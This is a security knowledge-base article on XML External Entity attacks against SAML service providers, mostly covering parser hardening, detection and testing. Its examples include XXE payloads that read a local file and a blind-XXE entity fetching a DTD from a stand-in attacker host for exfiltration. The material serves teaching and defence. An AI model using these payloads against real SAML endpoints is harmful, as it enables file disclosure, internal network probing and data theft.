---
title: XML External Entity (XXE) in SAML
module: Identity and Access Management
category: SAML
difficulty: Advanced
tags:
  - saml
  - xxe
  - cwe-611
  - xml
  - parser
type: concept
status: reviewed
created: 2026-11-27
updated: 2026-11-27
---

# XML External Entity (XXE) in SAML

> [!info]+ Key idea
>
> XML External Entity (XXE) is an attack where a crafted XML document makes a parser read a local file or make a network request before any SAML validation occurs. A SAML assertion signature does not prevent XXE, because parsing happens first. Disable DTDs and external entities in every parser that touches SAML.

## 1. Introduction: XXE in the SAML pipeline

The assertion consumer service (ACS) accepts base64-encoded XML from an untrusted browser. Before the service provider (SP) can verify a signature, an XML parser must build an in-memory tree from those bytes. XML supports a document type definition (DTD) that can declare entities, and an entity can be defined by a URI. If the parser resolves that URI, an attacker can turn a login attempt into a file read or an outbound request from the SP host.

This weakness is catalogued as CWE-611, Improper Restriction of XML External Entity Reference. OWASP maintains a dedicated prevention cheat sheet. Both sources describe the same core mechanism: the product processes an XML document with entities whose URIs resolve outside the intended sphere of control.

> [!warning]+ Authorized practice only
>
> The payloads below use a synthetic lab path and a lab-only address. Never test XXE against a production IdP or SP. Use an isolated environment as in [[38-Local-IdP-SP-Setup]].

XXE is not a SAML protocol flaw. It is an implementation flaw in the XML stack that SAML happens to use. That distinction matters for defence: fixing the parser fixes XXE across every XML feature in the application, while fixing only the SAML validation code does not.

## 2. How entities work

A DTD appears near the top of an XML document and can declare entities. An entity is a name that expands to content. Three forms matter for this attack.

### 2.1 Internal general entity

An internal entity expands to a string declared in the DTD. This is the basis of entity expansion denial of service, not file disclosure.

```xml
<!DOCTYPE foo [
  <!ENTITY lab "synthetic-lab-value">
]>
<foo>&lab;</foo>
```

### 2.2 External general entity

An external entity has a system identifier, a URI that the parser fetches. A `file` URI reads a local file; an `http` URI makes a request.

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///var/lab/synthetic-only.txt">
]>
<foo>&xxe;</foo>
```

If the application echoes the parsed value back to the attacker, the file content is disclosed. In SAML, the equivalent would be an entity inside the response that the SP later includes in an error message or a log that the attacker can read.

### 2.3 Parameter entities and blind XXE

Parameter entities are declared with `%` and can be used inside the DTD itself. They enable more complex attacks where data is exfiltrated through an outbound request rather than echoed in the response. This is called blind XXE: the attacker cannot see the parser's output directly, but the parser makes a request to a server the attacker controls, carrying the data in the URL.

```xml
<!DOCTYPE foo [
  <!ENTITY % remote SYSTEM "http://lab-attacker.example.test/collect.dtd">
  %remote;
]>
<foo>lab</foo>
```

The external DTD can declare a further entity that reads a local file and places it in a URL sent to the attacker's server. Defences must therefore block both local file access and outbound network access from the parser.

### 2.4 A SAML-shaped example

An attacker posts a base64 `SAMLResponse` whose XML begins with a DTD. The rest of the document may look like a normal response. The parser resolves the entity before the signature code runs.

```xml
<?xml version="1.0"?>
<!DOCTYPE samlp:Response [
  <!ENTITY xxe SYSTEM "file:///var/lab/synthetic-only.txt">
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                ID="_resp_lab">
  <samlp:Status>&xxe;</samlp:Status>
</samlp:Response>
```

Purpose: illustrate where a DTD and entity sit in a SAML-shaped document. Prerequisites: none; this is a lab-only illustration with a synthetic path. Explanation: the entity declaration is processed during parsing. A permissive parser replaces `&xxe;` with the contents of the named file. Expected output in a vulnerable lab parser: the synthetic file content appears in the parsed tree. Error handling: a hardened parser rejects the document before building the tree. Security considerations: do not use a real file path or a real address in examples. Limitations: illustration only, `NOT_TESTED` here. Testing: place a harmless text file at the lab path and confirm a hardened parser refuses to read it.

## 3. Variants

### 3.1 Local file disclosure

The attacker reads files readable by the SP process. Configuration files, tokens, and private keys are typical targets. In a container, the blast radius may be limited to mounted files; on a traditional host it can be broad.

### 3.2 Server-side request forgery

The attacker makes the parser send HTTP requests to internal services. Because the request originates from the SP host, it can reach systems that the attacker cannot reach directly. This can be used to probe internal ports or to trigger state-changing requests on internal endpoints. CWE-611 notes the relationship to CWE-918, server-side request forgery.

### 3.3 Denial of service

Entity expansion attacks, often called billion laughs, nest entity definitions so a small input expands into a huge output. A quadratic blowup uses one large entity referenced many times. Both exhaust memory or CPU. The W3C XML Signature Best Practices document also describes XPath and XSLT transforms that cause denial of service during signature processing; those are separate but related parser-level risks.

### 3.4 XInclude and schema tricks

Some parsers support XML Inclusions (XInclude), which can pull in external documents. Schema validation can also trigger fetches if the schema location is taken from the message. Both must be disabled or constrained to local, trusted files.

## 4. Why a signature does not help

A common misconception is that signature verification will reject a document with a DTD. It will not necessarily do so. The parser builds the tree first, resolving entities as it goes. By the time the verifier computes a digest, the attacker's file read or outbound request has already happened. If the parser mutates the document by expanding entities, the digest may fail, but the damage is done.

The correct order, from [[34-XML-Parser-Security]], is to harden the parser first, then verify the signature over the original bytes, then read validated data. Defences that rely on detecting a bad signature after parsing arrive too late.

## 5. Defensive configuration

### 5.1 Python

Use a maintained SAML library that already hardens its parser. The python3-saml toolkit added `defusedxml` in version 1.2.6 to prevent XXE and entity expansion attacks. If an application parses SAML directly, use `defusedxml` or a locked-down `lxml` parser.

```python
from defusedxml.ElementTree import fromstring, DefusedXmlException

try:
    root = fromstring(saml_bytes)
except DefusedXmlException:
    # DTD or entity construct detected: reject the response.
    raise
```

```python
from lxml import etree

parser = etree.XMLParser(
    resolve_entities=False,
    no_network=True,
    load_dtd=False,
    dtd_validation=False,
    huge_tree=False,
)
root = etree.fromstring(saml_bytes, parser=parser)
```

Purpose: parse SAML bytes with external entities and network access disabled. Prerequisites: `defusedxml` or `lxml`. Explanation: the first example uses the safe standard-library replacement. The second sets parser flags explicitly. `resolve_entities=False` prevents expansion, `no_network=True` blocks outbound fetches, and `load_dtd=False` refuses DTDs. Expected output: a tree for a safe document, an exception or a rejected document for a hostile one. Error handling: treat every parser error as a rejection. Security considerations: use the same hardened configuration on every code path that reads SAML, including debugging tools. Limitations: illustrative, `NOT_TESTED` here. Testing: parse the SAML-shaped entity example from section 2 and confirm no file is read.

### 5.2 Other ecosystems

The same principles apply in every language, though the APIs differ.

- Java DOM and SAX parsers should disallow DOCTYPE declarations entirely and disable external general and parameter entities. Setting the Apache Xerces feature `disallow-doctype-decl` to true is a common approach.
- .NET `XmlReaderSettings` should set `DtdProcessing` to `Prohibit` and `XmlResolver` to null.
- Node.js applications should use a maintained SAML library and avoid XML parsers that resolve external entities by default.
- PHP should use `libxml_disable_entity_loader` behaviour appropriate to the runtime version and avoid `LIBXML_NOENT`.

Verify the actual setting names against the library version in use, because parser APIs change. The invariant is constant: no DTD processing, no external entity resolution, no network access from the parser.

### 5.3 Defence in depth

Even with a hardened parser, add these layers:

- Enforce a maximum request body size at the web server and a maximum decompressed size in the application.
- Restrict outbound network access from the SP host with a firewall or network policy.
- Run the SP with a service account that can read only what it needs.
- Validate the SAML document against local schemas to reject unexpected structures.
- Never echo raw XML or parser errors to the browser.
- Monitor for repeated parse errors and unusual outbound requests.

## 6. Detection and testing

In a lab, confirm the defence with two checks. First, post a response containing the synthetic external entity and verify that the parser rejects it and that the lab file is never read. Second, post a response containing a nested entity expansion and verify that the request is rejected quickly without a memory spike.

Detection in production relies on logs. Useful signals include a spike in XML parse failures, error messages mentioning DTD or entity constructs, and outbound requests to unexpected addresses from the SP process. Do not rely on a web application firewall alone; XXE payloads are easy to encode in base64 form fields.

> [!note]+ Keep test payloads synthetic
>
> Use a harmless text file and a loopback or lab-only address in tests. Never point an XXE test at a real internal service or a real credential file. See [[Signed-Assertion-Validation-Lab]] for a structured validation exercise.

## 7. Security analysis

### 7.1 Assets and trust boundaries

The assets are files readable by the SP process, internal network services, and service availability. The trust boundary is the ACS endpoint. The parser sits inside the SP's trusted process but processes attacker-controlled data, so its configuration determines whether that boundary holds.

### 7.2 Threats and mitigations

| Threat | Mechanism | Mitigation |
|---|---|---|
| File disclosure | External entity with `file://` URI | Disable DTD and entity resolution |
| Internal network probing | External entity with `http://` URI | `no_network=True`, egress filtering |
| Blind exfiltration | Parameter entity in external DTD | Block all parser network access |
| Entity expansion denial of service | Nested entities | Disable expansion, limit tree size |
| XInclude fetch | Include element with external href | Disable XInclude, local schemas only |
| Information leak via errors | Raw parser messages in browser | Generic errors, private logs |

### 7.3 Residual risk

A hardened parser eliminates XXE, but other XML risks remain. Wrapping attacks exploit structural ambiguity without needing DTDs. Oversized documents can still consume memory if limits are wrong. Keep the full set of parser controls from [[34-XML-Parser-Security]].

## 8. Common mistakes and misconceptions

- Believing signature verification happens before parsing. It does not.
- Disabling entity expansion but leaving DTD loading enabled.
- Blocking `file://` URIs but allowing `http://`, which still permits SSRF.
- Relying on a web application firewall instead of fixing the parser.
- Using different parser settings in a debug endpoint than in production.
- Echoing parser exceptions to the browser, which helps an attacker tune a payload.
- Allowing the message to specify a schema location that the parser fetches.

## 9. Relation to other validation topics

- [[34-XML-Parser-Security]] covers the full set of parser settings.
- [[27-XML-Signature-Wrapping]] covers structural attacks that do not need XXE.
- [[28-Signature-Validation-Errors]] covers signature failures, including those caused by parser changes.
- [[21-HTTP-Redirect-Binding]] covers the compressed binding and its size limits.
- [[42-Assertion-Inspection]] shows safe inspection of captured responses.

## 10. Summary

XXE turns the SAML parser into a file reader or a network client before any signature check runs. Disable DTDs, external entity resolution, entity expansion, and parser network access. Use a maintained SAML library or a hardened parser such as `defusedxml` or a locked-down `lxml` configuration. Add size limits, egress filtering, least-privilege service accounts, local schema validation, and careful logging. Test only with synthetic files and lab-only addresses.


## 8. A closer look at the DTD mechanism

A document type definition can declare entities in two ways. A general entity is referenced in the document body with an ampersand and a semicolon. A parameter entity is referenced inside the DTD itself with a percent sign. Both can have a system identifier that tells the parser where to find the replacement content. The parser may treat that identifier as a file path, a network address, or another URI scheme.

The distinction matters for detection. A general entity that is echoed into an error message produces visible file content. A parameter entity can be used to build a request to an attacker-controlled server, carrying data in the URL. The second case produces no output in the application, which is why it is called blind XXE. A defender who only looks for file content in responses will miss it.

The OWASP prevention cheat sheet recommends disabling DTDs entirely for XML processors that do not need them. SAML does not need them. A SAML message with a DTD should be rejected, not sanitised. Attempting to strip the DTD and continue is dangerous because the document may change in ways that affect verification. Reject the whole message.

External DTDs can also appear through a `DOCTYPE` declaration with a `SYSTEM` identifier that points to a remote schema. A parser that fetches it will make an outbound request. Disabling DTD loading stops this. Local schema validation is a separate, controlled operation that loads a file chosen by the application, not by the message.

## 9. XXE and the validation sequence

It helps to place XXE in the full validation sequence from [[37-SAML-Assertion-Validation-Steps]]. Decoding and parsing are steps one and two. Signature verification is step five. An external entity is resolved during step two. By the time step five rejects the document, the file read or outbound request has already happened. No change to signature policy can undo it.

```mermaid
flowchart TD
  A["Attacker posts encoded SAML"] --> B["Decode form field"]
  B --> C{"DTD allowed?"}
  C -->|Yes| D["Parser resolves external entity"]
  D --> E["File read or outbound request"]
  C -->|No| F["Parser rejects or ignores DTD"]
  F --> G["Signature verification"]
  G --> H["Condition checks"]
  D --> I["Damage already done"]
```

The diagram shows why the decision must happen before signature verification. The branch to the file read occurs at the parser, not at the signature checker.

This ordering also explains why a hardened parser is required in every tool that touches a captured message. The SP may have a safe parser, but a debugging script that uses the standard library can still trigger XXE. Keep a single hardened parser factory and use it in the application, the test scripts, and any inspection helper.

## 10. Distinguishing XXE from related weaknesses

XXE is often discussed with server-side request forgery because both produce outbound requests from the server. CWE-611 notes the relationship to CWE-918. The difference is the input format: XXE is triggered by XML entity resolution, while SSRF is triggered by an application fetching a URL supplied by a user. Fixing the parser stops XXE but does not stop an application that fetches a metadata URL from a user-supplied value. Both controls belong in the same review.

Billion laughs and quadratic blowup are sometimes grouped with XXE, but they are entity expansion denial of service rather than external entity access. They are stopped by the same setting, `resolve_entities=False`, plus limits on tree size. Treat them as one parser-hardening task with two outcomes.

XInclude is another relative. It lets an XML document pull in another document using an include element. A parser that processes XInclude by default can read files even when entity resolution is disabled. Check the parser documentation and disable it. SAML does not use XInclude.

## 11. Building a detection story

XXE attempts leave several traces. The parser may log a warning about a DTD or an undeclared entity. The web server may show a request body with the literal string `DOCTYPE` or `SYSTEM` before base64 decoding. Outbound network logs may show an unexpected request from the SP process. Any one of these is worth investigating; two together are a strong signal.

Do not rely on a web application firewall to catch XXE. The payload is base64 encoded in a form field, so a simple string match will not see it. A firewall that decodes the field may help, but it adds complexity and can be bypassed by encoding variations. The parser is the reliable control.

Keep a runbook that tells an operator what to check when an XXE attempt is suspected. The first question is whether any file was read or any request was made. The second is whether the parser settings are correct on every path. The third is whether the logs contain enough detail to answer the first two without replaying the payload.


## 12. Building a reusable XXE test

Keep three tiny payloads in the lab, each with a harmless target. The first declares an external general entity that points to a synthetic text file. The second declares a parameter entity that points to a loopback address on an unused port. The third declares nested entities that would expand into a large string. None of these targets holds real data or reaches a real service.

Run each payload through every XML path in the lab: the SP ACS endpoint, the metadata import function, and any inspection script. A correct configuration rejects all three before any file read, network request, or expansion. Record which path fails first. If one path accepts a payload, fix it before continuing; a single permissive parser is enough to make the whole deployment vulnerable.

Automate the test where possible. A few lines of Python that assert an exception for each payload will catch a regression after a library upgrade. Keep the assertions about behaviour, not about exact error strings, because parser messages vary. The goal is to prove that no data was read and no request was made, not to match a particular wording.

## 13. Final defensive summary

The complete XXE defence has four layers. The first is a parser that refuses DTDs and external entities. The second is a limit on input and decompressed size. The third is a process with minimal file access and no unnecessary outbound network access. The fourth is detection through logs and metrics. Each layer is simple; together they make XXE impractical in the lab and in production.

Do not weaken the first layer to accommodate a partner. SAML does not need DTDs, so there is no legitimate reason for an IdP to send one. If a partner's toolkit emits a DTD, reconfigure that toolkit. Accepting a DTD to keep a partner working converts a configuration inconvenience into a persistent file-read risk on the SP host.

The relationship to signature validation deserves one last statement. Signature verification protects the meaning of a message after it has been parsed. XXE happens during parsing. A hardened parser is therefore a prerequisite for every other SAML check, not an alternative to them. See [[34-XML-Parser-Security]] for the full parser configuration and [[37-SAML-Assertion-Validation-Steps]] for the ordered sequence.

## 14. Closing statement

XXE is a parser problem with security consequences that arrive before SAML validation begins. Disable DTDs and external entities, bound input size, restrict process privileges and network access, log parse failures privately, and test the configuration after every dependency change. SAML has no legitimate need for a document type definition, so a document that contains one can be rejected outright. That simple rule removes the entire attack class.

A final note about documentation and incident records. When writing about an XXE test, describe the shape of the payload and the expected rejection, but do not publish a working payload that points at a real path or address. The lab exercise in [[Signed-Assertion-Validation-Lab]] uses synthetic targets for exactly this reason. Security notes should teach the mechanism without turning into a reusable attack kit against systems the reader does not own.

In an incident record, note which parser rejected the payload and at which stage. That tells a future reader whether the control worked as designed. If the payload was rejected by a web application firewall rather than by the parser, record that distinction, because a firewall rule is a weaker control than a parser configuration. The durable fix is always in the parser.
## References

- [OWASP XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html) — OWASP. Accessed 2026-11-27.
- [MITRE CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html) — MITRE. Accessed 2026-11-27.
- [OASIS SAML 2.0 Security and Privacy Considerations](http://docs.oasis-open.org/security/saml/v2.0/saml-sec-consider-2.0-os.pdf) — OASIS. 1 March 2005. Accessed 2026-11-27.
- [W3C XML Signature Best Practices](https://www.w3.org/TR/xmldsig-bestpractices/) — W3C. 11 April 2013. Accessed 2026-11-27.
- [defusedxml documentation](https://defusedxml.readthedocs.io/) — defusedxml project. Accessed 2026-11-27.
- [lxml documentation](https://lxml.de/) — lxml project. Accessed 2026-11-27.
- [python3-saml toolkit](https://github.com/SAML-Toolkits/python3-saml) — SAML-Toolkits. Accessed 2026-11-27.
- [MITRE CWE-918: Server-Side Request Forgery](https://cwe.mitre.org/data/definitions/918.html) — MITRE. Accessed 2026-11-27.
